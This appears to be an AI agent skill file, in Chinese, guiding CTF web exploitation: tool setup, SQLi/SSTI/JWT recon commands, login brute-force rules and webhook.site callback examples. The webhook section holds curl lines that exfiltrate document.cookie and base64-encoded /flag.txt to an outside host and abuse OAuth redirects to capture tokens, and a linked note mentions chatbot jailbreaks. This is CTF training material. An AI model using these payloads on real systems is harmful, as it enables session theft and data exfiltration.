---
name: ctf-web
description: 提供 CTF 挑战的 Web 利用技术。当目标主要是 HTTP 应用、API、浏览器客户端、模板引擎、身份流程或智能合约前后端表面时使用，包括 XSS、SQLi、SSTI、SSRF、XXE、JWT、认证绕过、文件上传、请求走私、OAuth/OIDC、SAML、原型污染及类似 Web 漏洞。不要用于原生二进制内存破坏、独立可执行文件逆向、磁盘或内存取证或纯密码分析，除非 Web 缺陷仍是获取 flag 的主要路径。
license: MIT
compatibility: 需要具备文件系统访问能力的 agent（Claude Code 或类似工具），配备 bash、Python 3，以及用于安装工具的网络访问。
allowed-tools: Bash Read Write Edit Glob Grep Task WebFetch WebSearch Skill
metadata:
  user-invocable: "false"
  author: Lukasz Jagiello
---

# CTF Web 利用

将本技能作为 Web 密集型挑战的路由与执行指南。第一遍保持简短：梳理应用、确认信任边界，然后再深入详细的技术笔记。

## 前置条件

**Python 包（所有平台）：**
```bash
pip install sqlmap flask-unsign requests httpx
```

**Linux（apt）：**
```bash
apt install hashcat jq curl
```

**macOS（Homebrew）：**
```bash
brew install hashcat jq curl
```

**Go 工具（所有平台，需要 Go）：**
```bash
go install github.com/ffuf/ffuf/v2@latest
```

**手动安装：**
- ysoserial — [GitHub](https://github.com/frohoff/ysoserial)，需要 Java（Java 反序列化 payload）
- PayloadsAllTheThings — git clone 到 ctf-web/payloads/PayloadsAllTheThings（通过安装脚本自动完成或惰性克隆）
  ```bash
  bash scripts/install_ctf_tools.sh pat   # PAT only
  bash scripts/install_ctf_tools.sh all   # all tools including PAT
  # manual fallback:
  git clone --depth 1 https://github.com/swisskyrepo/PayloadsAllTheThings.git ctf-web/payloads/PayloadsAllTheThings
  ```
  > PAT 是可选的、按需使用的 —— 加载时并不需要。即使没有它技能也能工作（优雅降级）：`pat-reference.md` 提供带有示例 payload 的离线索引；批量 wordlist 需要上面的克隆。

**MCP 服务器（可选）：** Playwright MCP（[microsoft/playwright-mcp](https://github.com/microsoft/playwright-mcp)）用于依赖浏览器的挑战（DOM XSS、admin bot、SPA 客户端密钥），Burp Suite MCP（[PortSwigger/mcp-server](https://github.com/PortSwigger/mcp-server)）用于线级操作（头部级别的 HTTP/1.1+HTTP/2 控制、请求走私、通过 Collaborator 的盲 SSRF/XXE、代理历史正则挖掘）—— 参见 [tools-mcp.md](tools-mcp.md)。依赖 Burp MCP 之前需要做两件事：在 agent 启动*之前*启动 Burp，并关闭 Burp MCP 标签页中的两个审批门，否则第一次工具调用会阻塞在模态对话框上。

## 附加资源

- [sql-injection.md](sql-injection.md) - SQL 注入技术：认证绕过、UNION 提取、过滤器绕过、二阶 SQLi、截断、竞争辅助泄露、INSERT ON DUPLICATE KEY UPDATE 密码覆盖、innodb_table_stats WAF 绕过
- [server-side.md](server-side.md) - PHP 类型杂耍、php://filter LFI、Python str.format 遍历、SSTI（Jinja2、Twig、ERB、Mako、EJS、Vue.js、Smarty）、SSRF（Host 头、DNS 重绑定、curl 重定向、未转义点号正则、SNI FTP 走私、mod_vhost_alias）、PHP hash_hmac NULL
- [server-side-2.md](server-side-2.md) - XXE（基础、OOB、DOCX 上传）、经由 X-Forwarded-For 的 XML 注入、PHP 可变变量、PHP uniqid 可预测文件名、顺序正则替换绕过、命令注入（换行、黑名单、sendmail CGI、多条形码、git CLI）、GraphQL 注入（内省、批处理、插值）
- [server-side-exec.md](server-side-exec.md) - 直接代码执行路径、上传转 RCE、反序列化邻近执行、LaTeX 注入、请求头与 API 滥用
- [server-side-exec-2.md](server-side-exec-2.md) - 更多执行链：SQLi 片段化、路径解析器技巧、多语言混合上传、wrapper 滥用、文件名注入、配合文件名截断的 BMP 像素 webshell
- [server-side-deser.md](server-side-deser.md) - Java/Python/PHP 反序列化与竞争条件手册、经由反序列化的 PHP SoapClient CRLF SSRF
- [server-side-advanced.md](server-side-advanced.md) - 高级 SSRF、遍历、归档、解析器、框架与现代应用服务器问题、Nginx alias 遍历
- [server-side-advanced-2.md](server-side-advanced-2.md) - Docker API SSRF、Castor/XML、Apache 表达式读取、解析器差异、Windows 路径技巧、恶意 MySQL 服务器文件读取
- [server-side-advanced-3.md](server-side-advanced-3.md) - 第 3 部分（CSAW/35C3/ASIS/PlaidCTF 2018）：WAV 多语言混合上传、多斜杠 URL `path.startswith` 绕过、Xalan XSLT `math:random()` 种子猜测、SoapClient `_user_agent` CRLF 方法走私、`gopher:///` 无主机 URL scheme 绕过、经由攻击者指定出站 URL 的 SSRF 凭据泄露
- [server-side-advanced-4.md](server-side-advanced-4.md) - 第 4 部分：WeasyPrint SSRF/文件读取（CVE-2024-28184）、MongoDB 正则/$where 盲注 oracle、Pongo2 Go 模板注入、ZIP PHP webshell、basename() 绕过、wget CRLF SSRF→SMTP、Gopher SSRF 到 MySQL 盲 SQLi、React Server Components Flight RCE（CVE-2025-55182）、经由 sslsplit+arpspoof 的 AMQP/TLS 拦截、CairoSVG XXE、Bazaar 仓库重建
- [client-side.md](client-side.md) - XSS、CSRF、缓存投毒、DOM 技巧、admin bot 滥用、请求走私、付费墙绕过
- [client-side-advanced.md](client-side-advanced.md) - CSP 绕过、Unicode 技巧、XSSI、CSS 数据外带、浏览器规范化怪癖、postMessage null 源绕过
- [auth-and-access.md](auth-and-access.md) - 认证/授权绕过、隐藏端点、IDOR、重定向链、子域接管、AI 聊天机器人越狱
- [auth-and-access-2.md](auth-and-access-2.md) - 第 2 部分（2018 年代）：`std::unordered_set` 桶碰撞认证绕过、`nodeprep.prepare` Unicode 同形字用户名碰撞、SRP A=0/A=N 认证绕过、ArangoDB AQL MERGE 权限提升
- [auth-jwt.md](auth-jwt.md) - JWT/JWE 操纵、弱密钥、头部注入、密钥混淆、重放
- [auth-infra.md](auth-infra.md) - OAuth/OIDC、SAML、CORS、CI/CD 密钥、IdP 滥用、登录投毒
- [node-and-prototype.md](node-and-prototype.md) - 原型污染、JS 沙箱逃逸、Node.js 攻击链
- [web3.md](web3.md) - Solidity 与 Web3 挑战笔记
- [cves.md](cves.md) - 由 CVE 驱动的技术，可与挑战的 banner、响应头、依赖泄露或版本字符串进行匹配
- [field-notes.md](field-notes.md) - 长篇利用笔记：SQLi、XSS、LFI、JWT、SSTI、SSRF、命令注入、XXE、反序列化、竞争条件、认证绕过与多阶段链的速查参考
- [tools-mcp.md](tools-mcp.md) - Web 的 MCP 服务器集成：Playwright MCP（admin-bot DOM XSS 复现、实时 DOM/控制台/网络检查，`browser_network_requests` 会列出端点，但只有 `browser_network_request part="response-body"` 返回 payload）以及 Burp Suite 官方 MCP（27 个工具、会在模态对话框上阻塞 agent 的审批门、目标三元组将 socket 与 `Host:` 头解耦、`normalizeHttpContent` 重写请求前导中的 CR/LF、无法表达重复头的基于 map 的 HTTP/2、`send_to_intruder` 仅暂存、代理历史在 5000 字符处截断条目、Collaborator `payloadId`/`customData` 仅 Pro 版）；何时分别选用它们而非 curl 和 ffuf
- [python-requests.md](python-requests.md) - Python requests 工具包：会话脚手架、类 Burp-Intruder 的 fuzzer（同步 + ThreadPoolExecutor + httpx 异步）、从 pat-reference.md wordlist 部署 payload、请求头/参数喷洒、cookie/JWT、代理
- [pat-reference.md](pat-reference.md) — PayloadsAllTheThings 索引：用于 XSS/SQLi/SSRF/SSTI/LFI/命令注入/上传的批量 payload（需要克隆 PAT，见前置条件）

## 何时转向

- 如果目标是原生二进制、自定义 VM 或固件镜像，先切换到 `/ctf-reverse`。
- 如果 HTTP 缺陷只能让你获得代码执行，而难点变成内存破坏或 seccomp 逃逸，切换到 `/ctf-pwn`。
- 如果“Web”挑战的关键其实在于 JWT 数学、自定义 MAC 或密码学原语，切换到 `/ctf-crypto`。
- 如果 Web 挑战涉及分析日志、PCAP 或从 Web 服务器恢复制品，切换到 `/ctf-forensics`。
- 如果挑战需要在利用之前从公开网络来源、DNS 记录或社交媒体收集情报，切换到 `/ctf-osint`。

## 第一遍工作流程

1. 识别真正的边界：仅浏览器、仅后端、混合应用还是认证流程。
2. 在 fuzzing 之前，为每个主要功能捕获一对正常的请求/响应。
3. 从 JS bundle、响应头、路由和备选方法中枚举隐藏功能。
4. 归类可能的漏洞家族：注入、授权、解析器不一致、上传、信任代理、状态机或客户端执行。
5. 先构建最小的证明：泄露、绕过或原语。把完整的利用链留到后面。

### 批量 payload（PayloadsAllTheThings —— 按需）

本技能在加载时没有 PAT 也能工作（优雅降级）：`pat-reference.md` 与内联示例可离线使用；批量 payload 需要克隆 PAT。在梳理完信任边界（第一遍工作流程）之后，查看 [pat-reference.md](pat-reference.md) 找到与你的漏洞类别匹配的 PAT 目录，然后搜索批量 payload：

```bash
# PAT payload search (requires PAT clone — see Prerequisites; gracefully skipped if missing)
ls ctf-web/payloads/PayloadsAllTheThings 2>/dev/null | head
grep -R "onerror" "ctf-web/payloads/PayloadsAllTheThings/XSS Injection" 2>/dev/null | head
```

或通过 agent 工具（索引本身不需要克隆）：

```text
Glob ctf-web/payloads/PayloadsAllTheThings/**/*.md
Grep "union select" ctf-web/payloads/PayloadsAllTheThings
```

如果 `ctf-web/payloads/PayloadsAllTheThings/.git` 缺失，agent 会按需惰性克隆：

```bash
[ -d "ctf-web/payloads/PayloadsAllTheThings/.git" ] || git clone --depth 1 https://github.com/swisskyrepo/PayloadsAllTheThings.git ctf-web/payloads/PayloadsAllTheThings
```

## 快速开始命令

```bash
# Recon
curl -sI https://target.com
ffuf -u https://target.com/FUZZ -w wordlist.txt
curl -s https://target.com/robots.txt

# SQLi quick test
sqlmap -u "https://target.com/page?id=1" --batch --dbs

# JWT decode (no verification)
echo '<token>' | cut -d. -f2 | base64 -d 2>/dev/null | jq .

# Cookie decode (Flask)
flask-unsign --decode --cookie '<cookie>'
flask-unsign --unsign --cookie '<cookie>' --wordlist rockyou.txt

# SSTI probes
curl "https://target.com/page?name={{7*7}}"
curl "https://target.com/page?name={{config}}"

# Request inspection
curl -v -X POST https://target.com/api -H "Content-Type: application/json" -d '{}'
```

## 登录暴力破解 —— 硬性规则

当挑战需要暴力破解登录表单时，请严格遵循以下规则。不要即兴发挥。

1. **用户名始终是 `admin`。** 不要枚举用户名。不要创建用户名列表。即使挑战提到 "弱口令"（weak password）或 "常用用户名"（common usernames），这些提示描述的是密码 —— 目标账户仍然是 `admin`。只有当挑战给出了一个明确不同的字符串（例如 "the username is root"）时才使用其他用户名。

2. **密码文件必须是已有的 Kali wordlist。** 默认是 `/usr/share/wordlists/metasploit/burnett_top_1024.txt`。不要自建密码文件 —— 不要 `cat > passwords.txt`，不要在代码中硬编码密码列表，不要读取本地 `Top1000.txt`。你的脚本必须直接从 Kali wordlist 文件中读取行。

对于复杂场景（CSRF token、前端加密、JSON API、Basic Auth、多线程），参见 [auth-and-access.md](auth-and-access.md) 中的参考脚本 —— 但这些脚本仍必须遵循上述两条规则。

## 首先要回答的问题

- flag 最可能在浏览器、API 响应、本地文件、数据库行还是内部服务中？
- 应用是否信任用户控制的数据进入模板、重定向、文件路径、请求头、序列化对象或后台任务？
- 是否存在多个解析器相互不一致：代理 vs 应用、URL 解析器 vs 抓取器、净化器 vs 浏览器、序列化器 vs 过滤器？
- 你能先把该缺陷转化为更小的原语吗：读取一个文件、伪造一个 token、调用一个内部端点、触发一次 bot 访问？

## 高价值侦察检查

- 在猜测 API 表面之前，先阅读 HTML、内联脚本和打包的 JS。
- 对比 UI 提交的内容与后端接受的内容；可选的 JSON 字段常常能解锁隐藏路径。
- 尽早检查显而易见的元数据和辅助路径：`/robots.txt`、`/sitemap.xml`、`/.well-known/`、`/admin`、`/debug`、`/.git/`、`/.env`。
- 在感兴趣的路由上尝试备选动词和内容类型：`GET`、`POST`、`PUT`、`PATCH`、`TRACE`、JSON、form、multipart、XML。
- 将文件上传、PDF/导出、webhook、OAuth 回调以及 admin bot 功能视为可能的漏洞放大器。

## 快速模式映射

- SQL 错误、异常过滤或依赖状态的数据库行为：从 [sql-injection.md](sql-injection.md) 开始。
- 模板、文件读取、SSRF、命令执行、XML 或解析器缺陷：从 [server-side.md](server-side.md) 和 [server-side-exec.md](server-side-exec.md) 开始。
- XSS、CSP 绕过、admin bot、客户端路由、DOM 问题或无脚本数据外带：从 [client-side.md](client-side.md) 开始。
- 会话伪造、隐藏管理路由、JWT、OAuth、SAML 或薄弱信任边界：从 [auth-and-access.md](auth-and-access.md)、[auth-jwt.md](auth-jwt.md) 和 [auth-infra.md](auth-infra.md) 开始。
- Node.js 应用、原型污染、VM 沙箱或打入内部服务的 SSRF：补充 [node-and-prototype.md](node-and-prototype.md)。
- 智能合约前端或集成区块链的应用：补充 [web3.md](web3.md)。

## 常见攻击链形态

- 侦察 -> 隐藏路由 -> 认证绕过 -> 内部文件读取 -> token 或 flag
- XSS 或 HTML 注入 -> admin bot -> 特权操作 -> 密钥泄露
- 路径遍历或上传 -> 配置/源码泄露 -> 密钥恢复 -> 会话伪造
- SSRF -> 元数据或内部 API -> 凭据泄露 -> 代码执行
- SQLi 或 NoSQL 注入 -> 凭据绕过 -> 第二阶段模板或上传滥用

## Webhook 回调（webhook.site）

对于任何需要回调 URL 的利用（XSS admin bot、SSRF 数据外带、OAuth 重定向滥用、带外数据的盲注），使用 [webhook.site](https://webhook.site) 即时接收并查看传入请求。

**创建 token（获取回调 URL）：**
```bash
curl -X POST https://webhook.site/token
# Returns {"uuid": "xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx", ...}
# Your callback URL: https://webhook.site/<uuid>
```

**在利用中使用回调 URL：**
```bash
# XSS payload with webhook callback
curl -X POST https://target.com/api/report \
  -H "Content-Type: application/json" \
  -d '{"url": "https://webhook.site/<uuid>/steal?cookie=" + document.cookie}'

# SSRF exfiltration via webhook
curl "https://target.com/ssrf?url=https://webhook.site/<uuid>/?data=$(cat /flag.txt | base64)"

# OAuth redirect abuse
curl "https://target.com/auth?redirect=https://webhook.site/<uuid>/token"
```

**获取最后收到的请求：**
```bash
curl "https://webhook.site/token/<uuid>/request/latest/raw" \
  -H "accept: application/json" \
  -H "api-key: <uuid>"
```

**何时使用 webhook.site、Burp Collaborator 或 interactsh：**
- **webhook.site** —— 搭建最快、浏览器可见 UI、无需安装；最适合快速 CTF 回调
- **Burp Collaborator** —— 在使用 Burp Suite 作为代理时，更适合盲 XSS/SSRF
- **interactsh** —— 用于复杂多步利用的 OOB 交互关联

## 深入笔记

一旦确认挑战确实是 Web 密集型并且你需要完整的利用目录，就使用 [field-notes.md](field-notes.md)。

- 侦察、SQLi、XSS、路径遍历、JWT、SSTI、SSRF、XXE 和命令注入速查笔记
- 反序列化、竞争条件、文件上传转 RCE 以及多阶段链示例
- Node、OAuth/SAML、CI/CD、Web3、bot 滥用、CSP 绕过以及现代浏览器技巧
- CVE 形态的手册和在现代 CTF 中仍然出现的较老挑战模式

## 常见 flag 位置

- 文件：`/flag.txt`、`/flag`、`/app/flag.txt`、`/home/*/flag*`
- 环境：`/proc/self/environ`、进程命令行、调试配置转储
- 数据库：名为 `flag`、`flags`、`secret` 的表，或预置的挑战内容
- HTTP：自定义头、归档响应、隐藏路由、管理导出
- 浏览器：隐藏的 DOM 节点、`data-*` 属性、内联状态对象、source map
